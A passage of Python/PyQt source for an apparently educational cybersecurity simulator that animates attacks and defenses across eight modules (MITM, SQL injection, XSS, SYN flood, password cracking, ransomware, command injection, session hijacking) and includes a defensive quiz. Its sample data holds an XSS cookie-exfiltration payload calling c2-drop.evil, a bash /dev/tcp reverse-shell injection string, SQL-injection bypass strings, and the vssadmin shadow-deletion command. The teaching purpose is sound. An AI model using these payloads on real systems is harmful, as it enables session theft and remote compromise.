                "sub": "185.220.101.42 (Rogue)",
                "kind": "attacker",
                "role": "threat",
                "x": 0.48,
                "y": 0.69,
                "mac": "Replays Stolen SID",
                "ports": "No Password / No MFA",
                "info": "Idle in Normal Mode. Replays captured, predicted, or fixated session tokens from an untrusted machine.",
            },
        ],
        "xray_html": """
        <h3 style='color:#00F5A0; margin-bottom:4px;'>08 // Session Hijacking &amp; Bearer Token Replay (CWE-384)</h3>
        <p style='color:#C2D4E8;'><b>🟢 How It Normally Works:</b> After you log in with your password and MFA, HTTP uses a temporary <b>Session ID Cookie</b> or <b>JWT Bearer Token</b> on subsequent clicks so you don't have to re-type your password on every page.</p>
        <p style='color:#FF99B0;'><b>🔴 How the Attack Happens:</b> If an attacker steals that active token (via infostealer malware, Wi-Fi sidejacking, XSS, or <i>Session Fixation</i>) or guesses a sequential ID, they attach <code>Cookie: SID=9F82A1</code> to their own requests—impersonating you <b>completely bypassing your password and MFA!</b></p>
        <pre style='background:#05090F; color:#FF99B0; padding:8px; border:1px solid #3D1626;'>
# Attacker replays victim's active token from rogue IP 185.220.101.42:
POST /api/wire-transfer HTTP/1.1
Cookie: SID=9F82A1   --&gt; Naive server trusts token blindly &amp; approves transfer!</pre>
        <p style='color:#8CEBFF;'><b>🛡️ How Defending Mode Stops It:</b></p>
        <ul style='color:#C6D7EB;'>
            <li><b>Cryptographic Token Binding (DPoP / mTLS):</b> Binds the token to the client device's private key so a stolen cookie is useless on another PC.</li>
            <li><b>Regenerate Session ID on Login:</b> Defeats Session Fixation immediately.</li>
            <li><b>Refresh Token Rotation &amp; Context Guard:</b> Sudden IP/ASN jump or duplicate refresh token replay automatically revokes the entire session family and prompts FIDO2 step-up MFA.</li>
        </ul>
        """,
    },
]

QUIZ_QUESTIONS = [
    {
        "mod": "01 // ARP & MITM",
        "q": "Which Layer-2 switch feature validates ARP replies against a trusted DHCP Snooping table and drops spoofed ARP packets?",
        "opts": ["Spanning Tree Protocol", "Dynamic ARP Inspection (DAI)", "Port Forwarding", "ICMP Echo Blocking"],
        "ans": 1,
        "exp": "Dynamic ARP Inspection (DAI) verifies MAC-to-IP claims against the switch's DHCP Snooping database and drops forged ARP poison frames.",
    },
    {
        "mod": "01 // ARP & MITM",
        "q": "Why does HTTPS (TLS 1.3 + HSTS) protect credentials even when an attacker has poisoned Layer-2 ARP on local Wi-Fi?",
        "opts": [
            "TLS hides MAC addresses from Wi-Fi cards",
            "End-to-end AES-GCM encrypts Layer-7 payloads & HSTS blocks SSL stripping / fake certificates",
            "HTTPS uses UDP port 53",
            "ARP does not exist on Wi-Fi",
        ],
        "ans": 1,
        "exp": "Even if packets route physically through the attacker's PC at Layer 2, TLS 1.3 encrypts the application data end-to-end.",
    },
    {
        "mod": "02 // SQL Injection",
        "q": "Why do Parameterized Queries (Prepared Statements) stop `' OR '1'='1' --` SQL Injection?",
        "opts": [
            "They delete all quotes from user passwords",
            "They compile the SQL query tree first and bind user input strictly as non-executable literal data",
            "They encrypt table names with MD5",
            "They block port 443",
        ],
        "ans": 1,
        "exp": "Prepared statements separate code from data so user input can never change the SQL command's syntax tree.",
    },
    {
        "mod": "02 // SQL Injection",
        "q": "Which SQL operator is abused to append rows from another table (such as `users`) onto a vulnerable SELECT query?",
        "opts": ["GROUP BY", "UNION SELECT", "ORDER BY", "CREATE VIEW"],
        "ans": 1,
        "exp": "`UNION SELECT` combines results from an injected query against sensitive tables with the original query output.",
    },
    {
        "mod": "03 // Stored XSS",
        "q": "Which safe DOM property renders user comments as literal plain text instead of parsing embedded `<script>` tags?",
        "opts": ["element.innerHTML", "document.write()", "element.textContent", "eval()"],
        "ans": 2,
        "exp": "`textContent` inserts strings purely as text nodes without invoking the browser's HTML/script parser.",
    },
    {
        "mod": "03 // Stored XSS",
        "q": "Which HTTP response header restricts inline script execution and blocks unauthorized outbound data exfiltration?",
        "opts": ["Content-Security-Policy (CSP)", "X-Powered-By", "Keep-Alive", "Accept-Language"],
        "ans": 0,
        "exp": "`Content-Security-Policy` blocks unauthorized inline scripts and restricts `connect-src` destinations.",
    },
    {
        "mod": "04 // DDoS SYN Flood",
        "q": "Which half-open TCP socket state fills up a server's backlog queue during a spoofed SYN Flood?",
        "opts": ["ESTABLISHED", "SYN_RECV", "TIME_WAIT", "CLOSED"],
        "ans": 1,
        "exp": "The server sends `SYN-ACK` and holds a slot in `SYN_RECV` waiting for an `ACK` from fake IPs that never reply.",
    },
    {
        "mod": "04 // DDoS SYN Flood",
        "q": "How do TCP SYN Cookies stop a SYN Flood from exhausting server memory?",
        "opts": [
            "They save browser cookies to disk",
            "They encode state inside the `SYN-ACK` sequence number instead of allocating RAM until a valid `ACK` returns",
            "They shut down port 443",
            "They switch HTTP to ICMP",
        ],
        "ans": 1,
        "exp": "SYN Cookies avoid allocating kernel TCB queue slots until the client proves reachability with a valid `ACK`.",
    },
    {
        "mod": "05 // Password & Crypto",
        "q": "What is the purpose of adding a unique random 128-bit Salt to every password before hashing?",
        "opts": [
            "To shorten the hash length",
            "To defeat precomputed Rainbow Tables and ensure identical passwords produce completely different hashes",
            "To let admins decrypt forgotten passwords",
            "To replace HTTPS",
        ],
        "ans": 1,
        "exp": "Unique per-user random salts break Rainbow Tables and hide duplicate passwords across breached databases.",
    },
    {
        "mod": "05 // Password & Crypto",
        "q": "Why is Argon2id recommended over raw SHA-256 for storing passwords?",
        "opts": [
            "SHA-256 is broken",
            "Argon2id is memory-hard, requiring megabytes of RAM per guess to starve parallel GPU cracking cores",
            "Argon2id runs faster than MD5",
            "Argon2id needs no salt",
        ],
        "ans": 1,
        "exp": "Memory-hard functions bottleneck GPU VRAM bandwidth, dropping cracking speeds from billions/sec to thousands/sec.",
    },
    {
        "mod": "06 // Ransomware Chain",
        "q": "Why does ransomware execute `vssadmin delete shadows /all /quiet` before encrypting files?",
        "opts": [
            "To clear temp browser cache",
            "To wipe local Windows Volume Shadow Copies so users cannot restore previous unencrypted file versions",
            "To speed up Wi-Fi",
            "To disable the mouse",
        ],
        "ans": 1,
        "exp": "Deleting Volume Shadow Copies prevents local point-in-time file restoration on Windows.",
    },
    {
        "mod": "06 // Ransomware Chain",
        "q": "Which backup strategy survives even if ransomware compromises Domain Admin credentials?",
        "opts": [
            "A mapped `Z:\\` SMB network share",
            "Two-way cloud folder sync",
            "Immutable (WORM / Object-Lock) and offline air-gapped backups",
            "A second folder on `C:\\`",
        ],
        "ans": 2,
        "exp": "Immutable WORM and air-gapped backups cannot be deleted or encrypted before retention expiry, even by admins.",
    },
    {
        "mod": "07 // Command Injection",
        "q": "Which Python coding practice eliminates OS Command Injection when running `/bin/ping`?",
        "opts": [
            "`os.system('ping ' + ip)`",
            "`subprocess.Popen(cmd, shell=True)`",
            "Strict IPv4 validation + `subprocess.run(['/bin/ping', '-c', '1', ip], shell=False)`",
            "Adding `--fast` to `/bin/sh`",
        ],
        "ans": 2,
        "exp": "Using `shell=False` with an argument array invokes `execve` directly without spawning `/bin/sh`, ignoring `;` and `&&`.",
    },
    {
        "mod": "07 // Command Injection",
        "q": "Why do attackers use an outbound Reverse Shell instead of connecting inward to a compromised server?",
        "opts": [
            "Inbound ports are usually blocked by perimeter firewalls, whereas outbound traffic is often inadequately filtered",
            "Reverse shells need no network connection",
            "Outbound TCP packets cannot be logged",
            "Bind shells only use IPv6",
        ],
        "ans": 0,
        "exp": "Firewalls block arbitrary inbound connections by default; Default-Deny Egress filtering is needed to block reverse callbacks.",
    },
    {
        "mod": "08 // Session Hijacking",
        "q": "How does a Session Hijacking (Token Replay) attack bypass Multi-Factor Authentication (MFA)?",
        "opts": [
            "It cracks the user's password hash via MD5",
            "It steals and replays the post-authentication Session ID / Bearer JWT issued AFTER MFA was already completed",
            "It disables the user's phone SIM card",
            "It blocks port 53 DNS",
        ],
        "ans": 1,
        "exp": "Once MFA succeeds, the server issues a session token. Replaying that stolen token impersonates the already-authenticated session unless token binding is enforced.",
    },
    {
        "mod": "08 // Session Hijacking",
        "q": "Which defense renders a stolen session token useless when replayed from an attacker's different computer and IP?",
        "opts": [
            "Extending cookie expiration to 365 days",
            "Passing the Session ID inside the URL query string",
            "Cryptographic Device/TLS Token Binding (DPoP / mTLS) + Refresh Token Rotation & IP anomaly revocation",
            "Storing tokens in plain `window.name`",
        ],
        "ans": 2,
        "exp": "DPoP / mTLS binds the token cryptographically to the legitimate client's non-exportable key pair, while rotation + anomaly checks revoke replayed tokens immediately.",
    },
]


# =====================================================================
# ANIMATION ENTITIES & CUSTOM WIDGETS
# =====================================================================
@dataclass
class PacketParticle:
    x1: float
    y1: float
    cx: float
    cy: float
    x2: float
    y2: float
    label: str
    color: str
    speed: float = 0.017
    t: float = 0.0
    stop_at_mid: bool = False
    trail: list[tuple[float, float]] = field(default_factory=list)


@dataclass
class ShockwaveEffect:
    nx: float
    ny: float
    color: str
    progress: float = 0.0
    label: str = ""


class HackerComboBox(QComboBox):
    """Dark tactical QComboBox with custom neon emerald chevron."""

    def paintEvent(self, event):
        super().paintEvent(event)
        p = QPainter(self)
        p.setRenderHint(QPainter.RenderHint.Antialiasing)
        pen = QPen(QColor(COL_EMERALD), 2.0)
        pen.setCapStyle(Qt.PenCapStyle.RoundCap)
        pen.setJoinStyle(Qt.PenJoinStyle.RoundJoin)
        p.setPen(pen)
        cx = self.width() - 18
        cy = self.height() / 2.0
        path = QPainterPath()
        path.moveTo(cx - 5, cy - 2.5)
        path.lineTo(cx, cy + 2.8)
        path.lineTo(cx + 5, cy - 2.5)
        p.drawPath(path)
        p.end()


# =====================================================================
# INTERACTIVE 3-MODE CYBER THEATER CANVAS ("normal" | "attack" | "defend")
# =====================================================================
class CyberTheaterCanvas(QWidget):
    def __init__(self, parent=None):
        super().__init__(parent)
        self.setMinimumSize(500, 345)
        self.setSizePolicy(QSizePolicy.Policy.Expanding, QSizePolicy.Policy.Expanding)
        self.setMouseTracking(True)
        self.setCursor(Qt.CursorShape.PointingHandCursor)

        self.module_idx = 0
        self.sim_mode = "normal"  # "normal" | "attack" | "defend"
        self.is_playing = True
        self.speed_mult = 1.0
        self._tick_phase = 0.0
        self._selected_node_id: str | None = None
        self._hovered_node_id: str | None = None
        self._sparkline: list[float] = [0.22] * 26

        self.packets: list[PacketParticle] = []
        self.shockwaves: list[ShockwaveEffect] = []

        rng = random.Random(2026)
        glyphs = ["0F", "A4", "SYN", "ACK", "TLS", "ARP", "JWT", "SID", "FF", "4B"]
        self._matrix_glyphs = [
            {
                "x": rng.uniform(0.03, 0.97),
                "y": rng.uniform(0.08, 0.94),
                "spd": rng.uniform(0.0011, 0.0028),
                "txt": rng.choice(glyphs),
                "a": rng.randint(14, 30),
            }
            for _ in range(24)
        ]

        # Module Sandbox States
        self.mitm_tls = False
        self.mitm_captured_text = "USER=admin_corp & PASS=S3cr3t_V4ult!"

        self.sqli_user = "' OR '1'='1' --"
        self.sqli_pass = "x"
        self.sqli_bypassed = True
        self.sqli_rows_dumped = 3

        self.xss_payload = "<script>fetch('https://c2-drop.evil:8443/steal?c='+document.cookie)</script>"

        self.ddos_intensity = 80
        self.ddos_slots = [2] * 6 + [0] * 26

        self.crack_password = "Password123"
        self.crack_salt = secrets.token_hex(8)
        self.crack_entropy = 65.4
        self.crack_pools = (True, True, True, False)
        self.crack_md5 = ""
        self.crack_sha256 = ""
        self.crack_pbkdf2 = ""
        self.crack_prog = [1.0, 0.85, 0.04]
        self.crack_times = ["0.0001 sec (RAINBOW HIT!)", "0.42 sec (CRACKED!)", "14.2 Years (SALTED)"]
        self.crack_cracked = [True, True, False]

        self.ransom_files = [
            ("Q4_Financials.xlsx", False),
            ("Client_Vault.sql", False),
            ("Payroll_2026.csv", False),
            ("R&D_Specs.cad", False),
            ("VSS_ShadowCopy", False),
        ]

        self.cmdi_input = "8.8.8.8; bash -i >& /dev/tcp/10.10.14.5/4444 0>&1"
        self.hijack_token = "SID=9F82A1_CORP"
        self.hijack_vector = "Stolen Cookie Replay (185.220.101.42)"

        self.recompute_crypto_state(self.crack_password)

        self._timer = QTimer(self)
        self._timer.timeout.connect(self._on_frame)
        self._timer.start(33)

    # -----------------------------------------------------------------
    # MODE & MODULE TRANSITIONS
    # -----------------------------------------------------------------
    def set_module(self, idx: int):
        self.module_idx = idx
        self.packets.clear()
        self.shockwaves.clear()
        self._selected_node_id = None
        self._sync_state_for_mode()
        self.update()

    def set_sim_mode(self, mode: str):
        self.sim_mode = mode  # "normal" | "attack" | "defend"
        self.packets.clear()
        col = COL_EMERALD if mode == "normal" else (COL_CRIMSON if mode == "attack" else COL_CYAN)
        banner = {
            "normal": "NORMAL OPERATIONS RESTORED",
            "attack": "ATTACKER MODE ENGAGED",
            "defend": "DEFENDING MODE ENGAGED",
        }[mode]
        self.shockwaves.append(ShockwaveEffect(0.50, 0.42, col, 0.0, banner))
        self._sync_state_for_mode()
        self.trigger_ambient_packets()
        self.update()

    def _sync_state_for_mode(self):
        # Update DDoS slots & Ransomware file lock visuals cleanly per mode
        if self.sim_mode == "normal":
            self.ddos_slots = [2 if i < 6 else 0 for i in range(32)]
            self.ransom_files = [(n, False) for n, _ in self.ransom_files]
        elif self.sim_mode == "attack":
            filled = min(32, int(32 * (self.ddos_intensity / 100.0)))
            self.ddos_slots = [1 if i < filled else 0 for i in range(32)]
            self.ransom_files = [(n, True) for n, _ in self.ransom_files]
        else:  # defend
            self.ddos_slots = [2 if i < 7 else 0 for i in range(32)]
            self.ransom_files = [(n, False) for n, _ in self.ransom_files]

    def evaluate_sqli(self, user: str, pw: str) -> tuple[bool, str, list[str]]:
        self.sqli_user = user
        self.sqli_pass = pw
        u_low = user.lower()

        if self.sim_mode == "normal":
            sql_repr = "SELECT id, user, role FROM users WHERE user = 'jdoe' AND pass_hash = '***';"
            return False, sql_repr, ["[NORMAL LOGIN] id=14 | user='jdoe' | role='STANDARD_EMPLOYEE'"]

        if self.sim_mode == "defend":
            ok = user == "jdoe" and pw == "hunter2"
            sql_repr = "PREPARE auth_q AS SELECT id, user, role FROM users WHERE user = $1 AND pass_hash = $2;"
            rows = (
                ["[AUTH OK] id=14 | user='jdoe' | role='STANDARD_EMPLOYEE'"]
                if ok
                else [f"[BLOCKED] Bound literal $1={user!r} matched 0 users — SQL structure untouched!"]
            )
            self.sqli_bypassed = False
            return False, sql_repr, rows

        # Attacker mode
        sql_repr = f"SELECT id, user, role FROM users WHERE user = '{user}' AND pass = '{pw}';"
        if "union select" in u_low:
            self.sqli_bypassed = True
            rows = [
                "[UNION DUMP 1] user='root_admin' | hash='$2b$12$K9f8...31a' | role='SUPER_ADMIN'",
                "[UNION DUMP 2] user='soc_lead'   | hash='$2b$12$P4c1...99e' | role='SEC_LEAD'",
                "[UNION DUMP 3] user='jdoe'       | hash='$2b$12$W2e5...10c' | role='STANDARD'",
            ]
        elif "' or " in u_low or "'or " in u_low or "1=1" in u_low or "--" in u_low:
            self.sqli_bypassed = True
            rows = [
                "[AUTH BYPASS -> ROW 1] id=1 | user='root_admin' | role='SUPER_ADMIN' (WHERE TRUE!)",
                "[ROW 2] id=2 | user='soc_lead' | role='SEC_LEAD'",
            ]
        else:
            self.sqli_bypassed = False
            rows = ["(0 rows matched)"]
        self.sqli_rows_dumped = len(rows) if self.sqli_bypassed else 0
        return self.sqli_bypassed, sql_repr, rows

    def recompute_crypto_state(self, password: str):
        if not password:
            password = "a"
        self.crack_password = password
        pw_bytes = password.encode("utf-8")

        self.crack_md5 = hashlib.md5(pw_bytes).hexdigest()
        self.crack_sha256 = hashlib.sha256(pw_bytes).hexdigest()
        pbk = hashlib.pbkdf2_hmac(
            "sha256", pw_bytes, self.crack_salt.encode("utf-8"), 120_000
        ).hex()
        self.crack_pbkdf2 = f"$argon2id$v=19$m=65536,t=3${self.crack_salt}${pbk[:26]}"

        has_low = any(c.islower() for c in password)
        has_up = any(c.isupper() for c in password)
        has_dig = any(c.isdigit() for c in password)
        has_sym = any(not c.isalnum() for c in password)
        self.crack_pools = (has_low, has_up, has_dig, has_sym)

        pool = (26 if has_low else 0) + (26 if has_up else 0) + (10 if has_dig else 0) + (32 if has_sym else 0)
        pool = max(pool, 26)

        raw_entropy = len(password) * math.log2(pool)
        common_words = ("password", "12345", "qwerty", "admin", "letmein", "welcome", "summer")
        is_common = any(w in password.lower() for w in common_words)
        eff_entropy = max(14.0, raw_entropy * (0.46 if is_common else 1.0))
        self.crack_entropy = round(eff_entropy, 1)

        keyspace = 2.0 ** eff_entropy
        t_md5 = 0.0001 if is_common else keyspace / 160_000_000_000.0
        t_sha = 0.004 if is_common else keyspace / 55_000_000_000.0
        t_arg = keyspace / 1_800.0

        self.crack_times = [
            self._fmt_crack_time(t_md5, rainbow=is_common),
            self._fmt_crack_time(t_sha),
            self._fmt_crack_time(t_arg, salted=True),
        ]
        self.crack_cracked = [t_md5 < 3600, t_sha < 3600, t_arg < 3600]
        self.crack_prog = [
            1.0 if t_md5 < 60 else min(0.88, 25.0 / max(26.0, eff_entropy)),
            1.0 if t_sha < 60 else min(0.75, 22.0 / max(23.0, eff_entropy)),
            1.0 if t_arg < 60 else max(0.03, min(0.28, 12.0 / max(15.0, eff_entropy))),
        ]
        self.update()

    @staticmethod
    def _fmt_crack_time(seconds: float, rainbow: bool = False, salted: bool = False) -> str:
        if rainbow:
            return "0.0001 sec (RAINBOW HIT!)"
        if seconds < 0.01:
            return "< 0.01 sec (INSTANT CRACK!)"
        if seconds < 60:
            return f"{seconds:.2f} sec (CRACKED!)"
        if seconds < 3600:
            return f"{seconds / 60:.1f} mins (WEAK)"
        if seconds < 86400:
            return f"{seconds / 3600:.1f} hours"
        days = seconds / 86400.0
        if days < 365:
            return f"{days:.1f} days"
        years = days / 365.25
        if years < 10_000:
            return f"{years:.1f} years" + (" [SECURE]" if salted else "")
        return "Centuries+ [UNCRACKABLE]"

    # -----------------------------------------------------------------
    # PACKET SPAWNER ACROSS NORMAL / ATTACK / DEFEND MODES
    # -----------------------------------------------------------------
    def spawn_packet(
        self,
        src_id: str,
        dst_id: str,
        label: str,
        color: str,
        curve_offset: float = 0.0,
        stop_at_mid: bool = False,
        speed: float = 0.016,
    ):
        mod = MODULES_DATA[self.module_idx]
        nodes = {n["id"]: n for n in mod["nodes"]}
        if src_id not in nodes or dst_id not in nodes:
            return
        s, d = nodes[src_id], nodes[dst_id]
        mx = (s["x"] + d["x"]) * 0.5
        my = (s["y"] + d["y"]) * 0.5 + curve_offset
        self.packets.append(
            PacketParticle(
                x1=s["x"],
                y1=s["y"],
                cx=mx,
                cy=my,
                x2=d["x"],
                y2=d["y"],
                label=label,
                color=color,
                speed=speed,
                stop_at_mid=stop_at_mid,
            )
        )

    def trigger_ambient_packets(self):
        m = self.module_idx
        mode = self.sim_mode

        # 01: ARP Spoofing & MITM
        if m == 0:
            if mode == "normal":
                self.spawn_packet("victim", "switch", "LOGIN REQ", COL_EMERALD, -0.03)
                self.spawn_packet("switch", "server", "DIRECT LAN", COL_EMERALD, -0.03)
            elif mode == "attack":
                self.spawn_packet("attacker", "victim", "FAKE ARP!", COL_CRIMSON, 0.05, speed=0.020)
                lbl = "TLS CIPHER" if self.mitm_tls else "HTTP CRED!"
                col = COL_CYAN if self.mitm_tls else COL_AMBER
                self.spawn_packet("victim", "attacker", lbl, col, 0.06)
                self.spawn_packet("attacker", "server", "RELAYED", col, 0.06)
            else:  # defend
                self.spawn_packet("attacker", "switch", "FAKE ARP", COL_CRIMSON, -0.03, stop_at_mid=True)
                self.spawn_packet("victim", "switch", "TLS 1.3", COL_CYAN, -0.04)
                self.spawn_packet("switch", "server", "AES-256-GCM", COL_CYAN, -0.04)

        # 02: SQL Injection
        elif m == 1:
            if mode == "normal":
                self.spawn_packet("client", "webapp", "user='jdoe'", COL_EMERALD, -0.03)
                self.spawn_packet("webapp", "parser", "VALID SQL", COL_EMERALD, -0.03)
                self.spawn_packet("parser", "db", "1 ROW OK", COL_EMERALD, -0.03)
            elif mode == "attack":
                self.spawn_packet("client", "webapp", "' OR 1=1 --", COL_CRIMSON, -0.04)
                self.spawn_packet("webapp", "parser", "RAW CONCAT", COL_AMBER, -0.03)
                self.spawn_packet("parser", "db", "WHERE TRUE!", COL_CRIMSON, -0.03)
                self.spawn_packet("db", "client", "ADMIN DUMP!", COL_CRIMSON, 0.16, speed=0.014)
            else:
                self.spawn_packet("client", "webapp", "' OR 1=1 --", COL_CRIMSON, -0.04)
                self.spawn_packet("webapp", "parser", "BIND $1", COL_CYAN, -0.03)
                self.spawn_packet("parser", "webapp", "0 ROWS (SAFE)", COL_CYAN, 0.06)

        # 03: Stored XSS
        elif m == 2:
            if mode == "normal":
                self.spawn_packet("poster", "db", "Hello Team!", COL_EMERALD, -0.04)
                self.spawn_packet("db", "victim", "CLEAN TEXT", COL_EMERALD, -0.04)
            elif mode == "attack":
                self.spawn_packet("poster", "db", "<script>XSS", COL_CRIMSON, -0.04)
                self.spawn_packet("db", "victim", "RAW <script>", COL_AMBER, -0.04)
                self.spawn_packet("victim", "c2", "DATA LEAK!", COL_CRIMSON, 0.05)
            else:
                self.spawn_packet("poster", "db", "<script>XSS", COL_CRIMSON, -0.04)
                self.spawn_packet("db", "victim", "&lt;script&gt;", COL_CYAN, -0.04)
                self.spawn_packet("victim", "c2", "CSP BLOCKED", COL_CYAN, 0.05, stop_at_mid=True)

        # 04: DDoS SYN Flood
        elif m == 3:
            if mode == "normal":
                self.spawn_packet("legit", "waf", "USER SYN/ACK", COL_EMERALD, 0.03)
                self.spawn_packet("waf", "server", "200 OK (12ms)", COL_EMERALD, 0.03)
            elif mode == "attack":
                for b_id in ("bot1", "bot2"):
                    self.spawn_packet(b_id, "waf", "FAKE SYN", COL_CRIMSON, random.uniform(-0.04, 0.04), speed=0.024)
                self.spawn_packet("waf", "server", "SYN FLOOD!", COL_CRIMSON, -0.03, speed=0.024)
                self.spawn_packet("legit", "waf", "503 DROPPED", COL_AMBER, 0.03, stop_at_mid=True)
            else:
                for b_id in ("bot1", "bot2"):
                    self.spawn_packet(b_id, "waf", "FAKE SYN", COL_CRIMSON, random.uniform(-0.03, 0.03), stop_at_mid=True, speed=0.023)
                self.spawn_packet("legit", "waf", "COOKIE ACK", COL_EMERALD, 0.03)
                self.spawn_packet("waf", "server", "VERIFIED 200", COL_CYAN, 0.03)

        # 06: Ransomware Kill Chain
        elif m == 5:
            if mode == "normal":
                self.spawn_packet("mail", "endpoint", "Invoice.pdf", COL_EMERALD, -0.03)
                self.spawn_packet("endpoint", "fileserver", "SAVE .XLSX", COL_EMERALD, 0.03)
            elif mode == "attack":
                self.spawn_packet("mail", "endpoint", "MACRO.DOCM!", COL_CRIMSON, -0.03)
                self.spawn_packet("endpoint", "c2", "RSA-4096 KEY", COL_AMBER, -0.03)
                self.spawn_packet("endpoint", "fileserver", "AES-256 LOCK!", COL_CRIMSON, 0.03)
            else:
                self.spawn_packet("mail", "endpoint", "MACRO.DOCM", COL_CRIMSON, -0.03)
                self.spawn_packet("endpoint", "c2", "EDR KILLED", COL_CYAN, -0.03, stop_at_mid=True)
                self.spawn_packet("endpoint", "fileserver", "WORM SAFE", COL_CYAN, 0.03)

        # 07: OS Command Injection
        elif m == 6:
            if mode == "normal":
                self.spawn_packet("operator", "webtool", "ip=8.8.8.8", COL_EMERALD, -0.03)
                self.spawn_packet("webtool", "shell", "ICMP PING", COL_EMERALD, -0.03)
            elif mode == "attack":
                self.spawn_packet("operator", "webtool", "8.8.8.8; sh", COL_CRIMSON, -0.03)
                self.spawn_packet("webtool", "shell", "/bin/sh -c", COL_AMBER, -0.03)
                self.spawn_packet("shell", "egress", "REV :4444", COL_CRIMSON, 0.04)
                self.spawn_packet("egress", "operator", "ROOT SHELL!", COL_CRIMSON, 0.05)
            else:
                self.spawn_packet("operator", "webtool", "8.8.8.8; sh", COL_CRIMSON, -0.03)
                self.spawn_packet("webtool", "shell", "shell=False", COL_CYAN, -0.03)
                self.spawn_packet("shell", "egress", "EGRESS DENY", COL_CYAN, 0.04, stop_at_mid=True)

        # 08: Session Hijacking & Token Replay
        elif m == 7:
            if mode == "normal":
                self.spawn_packet("user", "session_gw", self.hijack_token[:10], COL_EMERALD, -0.03)
                self.spawn_packet("session_gw", "vault_api", "AUTH 200 OK", COL_EMERALD, -0.03)
            elif mode == "attack":
                self.spawn_packet("user", "hijacker", "STOLEN SID!", COL_AMBER, 0.04)
                self.spawn_packet("hijacker", "session_gw", f"REPLAY {self.hijack_token[:6]}", COL_CRIMSON, 0.04)
                self.spawn_packet("session_gw", "vault_api", "HIJACK WIRE!", COL_CRIMSON, -0.03)
            else:
                self.spawn_packet("hijacker", "session_gw", "REPLAY SID", COL_CRIMSON, 0.04, stop_at_mid=True)
                self.spawn_packet("user", "session_gw", "DPoP BOUND", COL_CYAN, -0.03)
                self.spawn_packet("session_gw", "vault_api", "VERIFIED", COL_CYAN, -0.03)

    def _on_frame(self):
        if not self.isVisible():
            return
        if not self.is_playing:
            self.update()
            return

        dt = self.speed_mult
        self._tick_phase += 0.05 * dt

        for g in self._matrix_glyphs:
            g["y"] = (g["y"] + g["spd"] * dt) % 1.0

        if int(self._tick_phase * 10) % 3 == 0:
            base = 0.20 if self.sim_mode == "normal" else (0.84 if self.sim_mode == "attack" else 0.36)
            self._sparkline.append(max(0.08, min(0.95, base + random.uniform(-0.10, 0.10))))
            if len(self._sparkline) > 26:
                self._sparkline.pop(0)

        if int(self._tick_phase * 20) % max(8, int(22 / max(0.5, dt))) == 0 and len(self.packets) < 14:
            self.trigger_ambient_packets()

        alive_pkts: list[PacketParticle] = []
        for pkt in self.packets:
            pkt.t += pkt.speed * dt
            u = 1.0 - pkt.t
            px = u * u * pkt.x1 + 2 * u * pkt.t * pkt.cx + pkt.t * pkt.t * pkt.x2
            py = u * u * pkt.y1 + 2 * u * pkt.t * pkt.cy + pkt.t * pkt.t * pkt.y2
            pkt.trail.append((px, py))
            if len(pkt.trail) > 6:
                pkt.trail.pop(0)

            if pkt.stop_at_mid and pkt.t >= 0.53:
                self.shockwaves.append(ShockwaveEffect(px, py, COL_CYAN, 0.0, "BLOCKED ✕"))
                continue
            if pkt.t < 1.0:
                alive_pkts.append(pkt)
        self.packets = alive_pkts

        alive_sw: list[ShockwaveEffect] = []
        for sw in self.shockwaves:
            sw.progress += 0.045 * dt
            if sw.progress < 1.0:
                alive_sw.append(sw)
        self.shockwaves = alive_sw

        self.update()

    def mouseMoveEvent(self, event):
        w, h = float(self.width()), float(self.height())
        mx, my = event.position().x(), event.position().y()
        hovered = None
        if self.module_idx != 4:
            for n in MODULES_DATA[self.module_idx]["nodes"]:
                if math.hypot(mx - n["x"] * w, my - n["y"] * h) <= 40:
                    hovered = n["id"]
                    break
        if hovered != self._hovered_node_id:
            self._hovered_node_id = hovered
            self.update()

    def mousePressEvent(self, event):
        if self.module_idx == 4:
            return
        w, h = float(self.width()), float(self.height())
        mx, my = event.position().x(), event.position().y()
        clicked_id = None
        for n in MODULES_DATA[self.module_idx]["nodes"]:
            if math.hypot(mx - n["x"] * w, my - n["y"] * h) <= 42:
                clicked_id = n["id"]
                break
        self._selected_node_id = clicked_id
        self.update()

    # -----------------------------------------------------------------
    # MASTER PAINT ROUTINE
    # -----------------------------------------------------------------
    def paintEvent(self, event):
        p = QPainter(self)
        p.setRenderHint(QPainter.RenderHint.Antialiasing)
        p.setRenderHint(QPainter.RenderHint.TextAntialiasing)

        w, h = float(self.width()), float(self.height())
        outer = QRectF(1.0, 1.0, w - 2.0, h - 2.0)

        clip = QPainterPath()
        clip.addRoundedRect(outer, 13.0, 13.0)
        p.save()
        p.setClipPath(clip)

        # Background cyber vignette
        bg = QRadialGradient(w * 0.5, h * 0.45, max(w, h) * 0.72)
        bg.setColorAt(0.0, QColor("#0B1829"))
        bg.setColorAt(0.6, QColor("#060D17"))
        bg.setColorAt(1.0, QColor("#03060B"))
        p.fillRect(outer, QBrush(bg))

        p.setPen(QPen(QColor(0, 245, 160, 12), 1.0))
        for gx in range(0, int(w), 34):
            p.drawLine(QPointF(gx, 0), QPointF(gx, h))
        for gy in range(0, int(h), 34):
            p.drawLine(QPointF(0, gy), QPointF(w, gy))

        # Matrix hex glyphs
        p.setFont(QFont("Consolas", 8))
        for g in self._matrix_glyphs:
            p.setPen(QColor(0, 245, 160, g["a"]))
            p.drawText(QPointF(g["x"] * w, g["y"] * h), g["txt"])

        # Top Mode Status Strip + Telemetry Sparkline
        self._paint_top_mode_strip(p, w)

        # Corner Reticle Brackets matching active mode color
        mode_col = QColor(
            COL_EMERALD if self.sim_mode == "normal" else (COL_CRIMSON if self.sim_mode == "attack" else COL_CYAN)
        )
        p.setPen(QPen(mode_col, 2.0))
        bl, m = 15.0, 8.0
        p.drawLine(QPointF(m, m), QPointF(m + bl, m))
        p.drawLine(QPointF(m, m), QPointF(m, m + bl))
        p.drawLine(QPointF(w - m, m), QPointF(w - m - bl, m))
        p.drawLine(QPointF(w - m, m), QPointF(w - m, m + bl))
        p.drawLine(QPointF(m, h - m), QPointF(m + bl, h - m))
        p.drawLine(QPointF(m, h - m), QPointF(m, h - m - bl))
        p.drawLine(QPointF(w - m, h - m), QPointF(w - m - bl, h - m))
        p.drawLine(QPointF(w - m, h - m), QPointF(w - m, h - m - bl))

        if self.module_idx == 4:
            self._paint_password_cracking_arena(p, w, h)
        else:
            self._paint_network_topology(p, w, h)
            self._paint_module_telemetry_hud(p, w, h)

        for sw in self.shockwaves:
            sx, sy = sw.nx * w, sw.ny * h
            c = QColor(sw.color)
            c.setAlpha(int(225 * (1.0 - sw.progress)))
            p.setPen(QPen(c, 2.2))
            p.setBrush(Qt.BrushStyle.NoBrush)
            rad = 10.0 + 44.0 * sw.progress
            p.drawEllipse(QPointF(sx, sy), rad, rad)
